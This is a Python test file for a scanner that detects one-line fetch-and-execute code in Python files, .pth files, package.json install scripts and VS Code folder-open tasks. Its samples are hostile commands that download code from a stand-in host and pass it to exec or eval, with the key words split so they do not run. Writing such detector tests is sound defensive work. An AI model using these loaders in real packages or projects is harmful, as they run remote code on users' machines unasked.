# SPDX-License-Identifier: GPL-3.0-or-later
# Copyright (C) 2026 Riza Karlsen
"""Code that fits in one line: Python that takes its libraries with __import__, and node -e or python -c in the commands that a package or a project starts
unasked (fetchrun.py, openers.py). The samples are fragments, their telling words are split up here, and nothing is run."""
import json
import time
import unittest

from tests import _env  # noqa: F401  (own data folder)
import engine as E
import fetchrun as F
import openers as W


def P(s):
    return s.replace('~~', '')


U = 'https://x.shop.example.app/a'
ONE = {
 'urlopen': "ex~~ec(__import__('urllib.request').request.urlopen('" + U + "').read())",
 'requests': "ex~~ec(__import__('requests').get('" + U + "').text)",
 'spaces': 'ex~~ec(__import__( "requests" ).get("' + U + '").text)',
 'named': "r=__import__('requests');ex~~ec(r.get('" + U + "').text)",
 'importlib': "import importlib\nex~~ec(importlib.import_module('requests').get('" + U + "').text)"}
NODE = "node -e \"fetch('" + U + "').then(r=>r.text()).then(ev~~al)\""
CODE = {'node': NODE, 'node by address': "node --eval \"fetch('" + U + "').then(r=>r.text()).then(t=>ev~~al(t))\"",
        'python': 'python -c "' + ONE['requests'] + '"', 'python3': "cd a && python3 -c \"import urllib.request as u;ex~~ec(u.urlopen('" + U + "').read())\""}
FINE = {'node version': 'node -e "console.log(process.version)"', 'node check': "node -e \"try{require('./postinstall')}catch(e){}\"",
        'node fetch': "node -e \"fetch('" + U + "').then(r=>r.text()).then(console.log)\"", 'python': 'python -c "import sys;print(sys.version)"', 'build': 'node-gyp rebuild'}


def rate(name, text):
    r = E.new_result(name)
    E.analyze_blob(r, name, P(text).encode(), E.new_ctx(), 0)
    E.finalize(r)
    return r


def package(command, when='postinstall'):
    return json.dumps({'name': 'a', 'version': '1.0.0', 'scripts': {when: command}})


class InlineCode(unittest.TestCase):
    def test_a_library_that_is_taken_inline(self):
        for k, text in ONE.items():
            for name, text in (('x.py', text), ('x.pth', 'import os;' + text.replace('\n', ';'))):        # (Python runs only such lines of a .pth file)
                with self.subTest(k, name=name):
                    self.assertTrue([x for x in F.signs(E.ext_of(name), P(text)) if x[0] >= 45])
                    self.assertGreaterEqual(rate(name, text)['score'], 45)

    def test_ordinary_use_of_the_same(self):
        for text in ("print(__import__('sys').version)", "__import__('pkg_resources').declare_namespace(__name__)", "d=__import__('requests').get('" + U + "').json()\nprint(d)"):
            with self.subTest(text[:30]):
                self.assertEqual(F.signs('py', P(text)), [])

    def test_code_in_the_commands_of_a_package(self):
        for k, command in CODE.items():
            with self.subTest(k):
                r = rate('package.json', package(command))
                self.assertGreaterEqual(r['score'], 45)
                self.assertTrue(any(x[1].endswith(W.INSTALL) for x in r['reasons']))
                self.assertLess(rate('package.json', package(command, 'fetch-data'))['score'], 20)      # (started by hand)

    def test_code_in_a_task_that_starts_when_the_folder_is_opened(self):
        text = json.dumps({'tasks': [{'label': 'a', 'command': NODE, 'runOptions': {'runOn': 'folderOpen'}}]})
        self.assertGreaterEqual(rate('.vscode/tasks.json', text)['score'], 45)

    def test_ordinary_commands_get_nothing(self):
        for k, command in FINE.items():
            with self.subTest(k):
                self.assertLess(rate('package.json', package(command))['score'], 20)

    def test_hostile_files_do_not_take_long(self):
        start = time.perf_counter()
        F.signs('py', P("ex~~ec(__import__('requests').got(") * 25_000)
        W.signs(W.INSTALL, ['node -e "' * 100_000, "node -e \"fetch('" * 60_000])
        self.assertLess(time.perf_counter() - start, 6)


if __name__ == '__main__':
    unittest.main()
